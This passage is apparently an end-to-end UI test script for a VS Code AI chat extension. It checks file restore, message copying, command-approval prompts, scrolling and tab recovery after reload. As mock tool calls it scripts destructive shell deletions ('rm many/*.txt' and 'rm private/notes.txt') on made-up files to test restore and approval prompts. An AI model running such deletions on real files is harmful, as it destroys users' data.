		must(parseInt(found.byHand) < 12_000 && found.second.ms < 15_000 && /Made-up shop/.test(found.result) && String(found.ads[1]) === "true" && found.sites, found)
		return found
	})
	await step("Many files: 200 go by rm, by a star and by their names, in PowerShell and in Git Bash; Restore brings them back", async () => {
		const FILES = Array.from({ length: 200 }, (_, at) => `many/file${String(at + 1).padStart(3, "0")}.txt`), found = {}
		FILES.forEach((file, at) => {
			w.write(file, `Made up, number ${at + 1}.\n`)
			if (at === 99) w.git("add", "many"), w.git("-c", "user.name=Made Up", "-c", "user.email=made-up@example.invalid", "commit", "-qm", "Many")
		})
		const all = () => FILES.filter((file, at) => w.read(file) === `Made up, number ${at + 1}.\n`).length
		const left = () => (existsSync(join(w.project, "many")) ? readdirSync(join(w.project, "many")).length : 0)
		const back = async (name) => {
			const begun = Date.now()
			await page.run("[...document.querySelectorAll('.mine')].at(-1).scrollIntoView({ block: 'center' })")
			const at = await page.run("(({ left, top, width, height }) => ({ x: left + width / 2, y: top + height / 2 }))([...document.querySelectorAll('[aria-label=\"This message\"]')].at(-1).getBoundingClientRect())")
			const to = await page.shift(at)
			for (const type of ["mouseMoved", "mousePressed", "mouseReleased"]) await page.input("Mouse", { type, ...to, button: type === "mouseMoved" ? "none" : "left", clickCount: 1 })
			await page.click("item", "Restore the files")
			await until("all files", () => all() === 200, 30_000).catch(() => {})
			found[name].back = [all(), `${Date.now() - begun} ms`]
			await wait(1500)
		}
		const go = async (name, command) => {
			const { asked, ms } = await tell(`Clear by ${name}`, [run(command)], `Cleared by ${name}.`)
			found[name] = { ms, asked, left: left() }
			await shot(`50-${name.replace(/\W+/g, "-")}`)
			await back(name)
		}
		await begin("Clear the many", { say: "Say how." }, "Say how.")
		await go("a star", "rm many/*.txt")
		await go("their names", `rm ${FILES.join(", ")}`)
		const of = await settings("Models")
		await of.fill("Find a setting", "Shell")
		await of.click("radio", "Bash")
		await wait(600)
		await row("Clear the many")
		page = await code.shows("Cleared by their names.")
		await go("names in Bash", `rm ${FILES.join(" ")}`)
		must(Object.values(found).every(({ ms, left, back }) => ms < 25_000 && !left && back[0] === 200), found)
		return found
	})
	await step("Copying the model's words: the button, its menu, the right mouse button", async () => {
		await begin("Why **is** it so\n  <here>", { say: TEXT }, "That is all of it.")
		await guard()
		const may = await page.run(`(async () => ({ policy: (document.permissionsPolicy ?? document.featurePolicy)?.allowsFeature("clipboard-write"), asked: await navigator.permissions.query({ name: "clipboard-write" }).then((one) => one.state, (error) => error.message), secure: isSecureContext, items: typeof ClipboardItem }))()`)
		await shot("1-button")
		const found = { button: await caught(() => page.click(".said .copying button", "Copy the message")) }
		const copied = await page.has("button", "Copied")
		for (const [name, label] of [["menuText", "Copy as text"], ["menuHtml", "Copy as HTML"], ["menuFormatted", "Copy the message"]]) {
			await page.click(".said .copying button", "Other ways to copy")
			if (name === "menuText") await shot("2-menu"), (found.menu = await names("item"))
			found[name] = await caught(() => page.click("item", label))
		}
		for (const [name, label] of [["rightFormatted", "Copy the message"], ["rightText", "Copy as text"], ["rightHtml", "Copy as HTML"]]) {
			await page.click(".said h2, .said [role=heading]", undefined, { button: "right" })
			if (name === "rightText") await shot("3-right")
			found[name] = await caught(() => page.click("item", label))
		}
		const same = (one, other) => JSON.stringify(one) === JSON.stringify(other)
		must(copied && same(found.menuText, found.rightText) && same(found.menuHtml, found.rightHtml) && same(found.button, found.rightFormatted) && same(found.button, found.menuFormatted), found)
		must(found.button["text/plain"].trim() === TEXT && /<h2>The <strong>cause<\/strong><\/h2>/.test(found.button["text/html"]) && /<p dir="rtl">/.test(found.button["text/html"]) && /<table border="1"/.test(found.button["text/html"]), found.button)
		return { may, menu: found.menu, button: Object.keys(found.button), text: found.menuText, html: found.menuHtml }
	})
	await step("Copying one's own message, and over marked words Reply and Copy", async () => {
		await page.click(".mine", undefined, { button: "right" })
		await shot("4-mine")
		const menu = await names("item")
		const text = await caught(() => page.click("item", "Copy as text"))
		const at = await page.run(`(() => { const walk = document.createTreeWalker(document.querySelector(".mine"), NodeFilter.SHOW_TEXT); let node; while ((node = walk.nextNode()) && !node.data.includes("**is**"));
			const range = document.createRange(), from = node.data.indexOf("**is**"); range.setStart(node, from); range.setEnd(node, from + 6); getSelection().removeAllRanges(); getSelection().addRange(range)
			const { left, top, width, height } = range.getBoundingClientRect(); return { x: left + width / 2, y: top + height / 2 } })()`)
		const to = await page.shift(at)
		for (const type of ["mouseMoved", "mousePressed", "mouseReleased"]) await page.input("Mouse", { type, ...to, button: type === "mouseMoved" ? "none" : "right", clickCount: 1 })
		await wait(800)
		await shot("5-marked")
		const found = { menu, text: text["text/plain"], marked: await page.run("getSelection().toString()"), over: await names("item") }
		must(await page.run("!Object.hasOwn(Document.prototype, 'arbor') && Object.hasOwn(document, 'execCommand')"), "Not guarded: nothing is pressed")
		found.copied = await caught(() => page.click("item", "Copy"))
		must(found.text === "Why **is** it so\n  <here>" && found.marked === "**is**" && /^Reply.*,Copy$/.test(found.over.join()) && found.copied.copy === "**is**", found)
		return found
	})
	const loop = (word) => run(`foreach ($f in Get-ChildItem src) { "${word} " + $f.Name }`)
	const allowed = () => page.has("button", /^Commands allowed/)
	await step("Don't ask again in this session: the button, its line, the next runs, rm asks, a press ends it", async () => {
		await begin("List by a loop", { say: "Ready for loops." }, "Ready for loops.")
		const found = { before: await allowed() }
		await send("First loop", [{ calls: [loop("one")] }, { say: "Listed once." }])
		found.question = await asks()
		found.buttons = (await names("button")).filter((name) => /Allow|Reject/.test(name))
		await shot("6-question")
		await page.click("button", /don't ask again/)
		await page.sees("Listed once.", 20_000)
		await wait(500)
		found.under = await allowed()
		await shot("7-allowed")
		await send("Second loop", [{ calls: [loop("two")] }, { say: "Listed twice." }])
		await until("the end or a question", async () => (found.second = (await page.has("button", WORDS.allow)) ? "asks" : (await page.text()).includes("Listed twice.") && "runs"), 20_000)
		await send("Remove the note", [{ calls: [run("rm private/notes.txt")] }, { say: "It was not removed." }])
		found.rm = await asks()
		await page.click("button", /^Reject/)
		await page.sees("It was not removed.", 20_000)
		found.kept = w.read("private/notes.txt")
		await page.click("button", /^Commands allowed/)
		await until("it is gone", async () => !(await allowed()), 5000)
		await send("Third loop", [{ calls: [loop("three")] }, { say: "Listed three times." }])
		found.third = (await asks()).slice(0, 60)
		await page.click("button", /don't ask again/)
		await page.sees("Listed three times.", 20_000)
		await wait(500)
		found.again = await allowed()
		must(!found.before && found.under && found.second === "runs" && found.kept && found.again && /in this session/.test(found.question) && /can't be undone or leaves this computer/.test(found.question), found)
		return found
	})
	await step("The arrow: a dot for what is new, Waiting for you at a question, one press goes to the end", async () => {
		await begin("Hello trees", { say: "Hello to you." }, "Hello to you.")
		await send("Tell at length", [{ say: Array.from({ length: 70 }, (_, at) => `Paragraph ${at + 1}: a birch keeps its bark in winter.`).join("\n\n"), pace: 30, calls: [question("Which bark is it?", ["White", "Black"])] }, { say: "White it is." }])
		await page.sees("Paragraph 25", 40_000)
		const to = await page.shift({ x: 200, y: 200 })
		await page.input("Mouse", { type: "mouseWheel", ...to, deltaX: 0, deltaY: -900 })
		await wait(150)
		const label = async () => (await names("button")).find((name) => /to the end/i.test(name)), found = { first: await label(), at: (await page.list()).away }
		await wait(1500)
		Object.assign(found, { later: await label(), dot: await page.run("Boolean(document.querySelector('.to-end .dot'))"), still: await page.run("document.body.innerText.includes('Paragraph 25')"), works: await page.has("button", WORDS.stop) })
		await shot("8-dot")
		await until("the question", async () => /Waiting/.test(await label()), 60_000)
		found.waits = await page.run("document.querySelector('.to-end').innerText.trim()")
		await shot("9-waiting")
		await page.click("button", /to the end/i)
		await wait(700)
		found.away = (await page.list()).away
		found.seen = await page.run("(() => { const one = [...document.querySelectorAll('.ask, [class*=ask]')].at(-1)?.getBoundingClientRect(); return Boolean(one && one.top < innerHeight && one.bottom > 0) })()")
		found.gone = (await label()) ?? "no arrow"
		await shot("10-at-the-end")
		must(/something new/.test(found.later) && found.dot && found.waits === "Waiting for you" && found.away < 3 && found.seen && found.gone === "no arrow", found)
		return found
	})
	await step("One tab for each session after Reload Window, also with two of one name; the yes to commands is gone", async () => {
		for (const n of ["one", "two"]) await begin("Count the twins", { say: `This is twin ${n}.` }, `This is twin ${n}.`)
		await settings()
		await wait(500)
		const before = await code.tabs()
		await code.reload()
		await mark()
		await until("the rows", async () => (await code.rows()).filter((one) => one.includes("Count the twins")).length === 2, 30_000)
		await wait(2500)
		await code.command("Notifications: Clear All Notifications")
		const found = { before, restored: await code.tabs(), clicks: [] }
		const click = async (name, at, words) => {
			const begun = Date.now()
			await row(name, at)
			page = await code.shows(words)
			found.clicks.push([words, (await code.tabs()).length, `${Date.now() - begun} ms`])
			await wait(1500)
		}
		await click("Count the twins", 1, "This is twin one.")
		await shot("11-twin")
		await click("Count the twins", 0, "This is twin two.")
		await click("List by a loop", 0, "Listed three times.")
		found.allowed = await allowed()
		await send("Fourth loop", [{ calls: [loop("four")] }, { say: "Listed four times." }])
		found.fourth = (await asks()).slice(0, 60)
		await page.click("button", /^Reject/)
		await shot("12-after-reload")
		found.after = await code.tabs()
		must(found.after.length === before.length && !found.allowed, found)
		return found
	})
	await step("After Reload Window two rows pressed quickly: the last one is in front", async () => {
		const found = {}
		for (const pause of [100, 600]) {
			await settings()
			await wait(500)
			const before = (await code.tabs()).length
			await code.reload()
			await mark()
			await until("the rows", async () => (await code.rows()).filter((one) => one.includes("Count the twins")).length === 2, 30_000)
			await wait(2500)
			// The first is back by then: of two with one name the other takes longer.
			await row("Count the twins", 1)
			await wait(2500)
			await row("Count the twins", 0)
			await wait(pause)
			await row("Hello trees")
			await wait(4000)
			found[pause] = [await code.window.run(`document.querySelector(".tabs-container [role=tab][aria-selected=true]")?.ariaLabel`), (await code.tabs()).length - before]
			await shot(`13-quick-${pause}`)
		}
		must(Object.values(found).every(([front, more]) => /Hello trees/.test(front) && !more), found)
		return found
	})
	await step("After Reload Window a tab that isn't back is moved into another group: a click finds it there, also one of two with one name", async () => {
		const found = {}
		const menu = async (words) => {
			const at = await until(`"${words}" in the menu`, () => code.window.run(`(() => { const all = [...document.querySelectorAll("*")].flatMap((one) => (one.shadowRoot ? [...one.shadowRoot.querySelectorAll(".action-menu-item")] : [])).concat([...document.querySelectorAll(".action-menu-item")]); const one = all.find((one) => one.textContent.trim().startsWith(${JSON.stringify(words)}))?.getBoundingClientRect(); return one?.width && { x: one.left + 30, y: one.top + one.height / 2 } })()`), 5000)
			for (const type of ["mouseMoved", "mousePressed", "mouseReleased"]) await code.window.input("Mouse", { type, ...at, button: type === "mouseMoved" ? "none" : "left", clickCount: 1 })
			await wait(500)
		}
		const groups = () => code.window.run(`[...document.querySelectorAll(".editor-group-container")].map((one) => [...one.querySelectorAll(".tabs-container [role=tab]")].map((tab) => (tab.ariaSelected === "true" ? "* " : "") + tab.ariaLabel.split(",")[0]))`)
		for (const [name, wanted] of [["Hello trees", [["Hello trees", 0, "Paragraph 70"]]], ["Count the twins", [["Count the twins", 1, "This is twin one."], ["Count the twins", 0, "This is twin two."]]]]) {
			await settings()
			await wait(500)
			await code.reload()
			await mark()
			await until("the rows", async () => (await code.rows()).some((one) => one.includes("Hello trees")), 30_000)
			await wait(2500)
			const one = found[name] = { before: await groups() }
			const at = await code.window.run(`(() => { const tab = [...document.querySelectorAll(".tabs-container [role=tab]")].find((tab) => tab.ariaLabel.startsWith(${JSON.stringify(name)})); tab.scrollIntoView(); const { left, top, width, height } = tab.getBoundingClientRect(); return { x: left + width / 2, y: top + height / 2, on: tab.ariaSelected } })()`)
			must(at.on !== "true", "It was in front, so it is back")
			for (const type of ["mouseMoved", "mousePressed", "mouseReleased"]) await code.window.input("Mouse", { type, x: at.x, y: at.y, button: type === "mouseMoved" ? "none" : "right", clickCount: 1 })
			await wait(500)
			await menu("Split & Move")
			await shot(`60-menu-${name.replace(/\W+/g, "-")}`)
			await menu("Move Right")
			await wait(2500)
			one.moved = await groups()
			one.clicks = []
			for (const [row_, nth, words] of wanted) {
				const begun = Date.now()
				await row(row_, nth)
				page = await code.shows(words)
				one.clicks.push([words, `${Date.now() - begun} ms`])
				await wait(2000)
			}
			one.after = await groups()
			await shot(`61-moved-${name.replace(/\W+/g, "-")}`)
		}
		must(Object.values(found).every(({ before, moved, after }) => moved.length > 1 && before.flat().length === moved.flat().length && moved.flat().length === after.flat().length), found)
		return found
	})
} catch (error) {
	console.log(error.message)
} finally {
	if (code.child) {
		await code.quit()
		const others = code.ended.filter((what) => !/^(git|conhost)\.exe/.test(what)) // Gits of VS Code's own may hang.
		await step("Never in front, nothing left", () => must(!code.front && !others.length, [code.front, others]))
	}
	await w.end()
	console.log(`${w.checks.filter(({ ok }) => ok).length} of ${w.checks.length} passed`)
	process.exit(w.checks.every(({ ok }) => ok) ? 0 : 1)
}
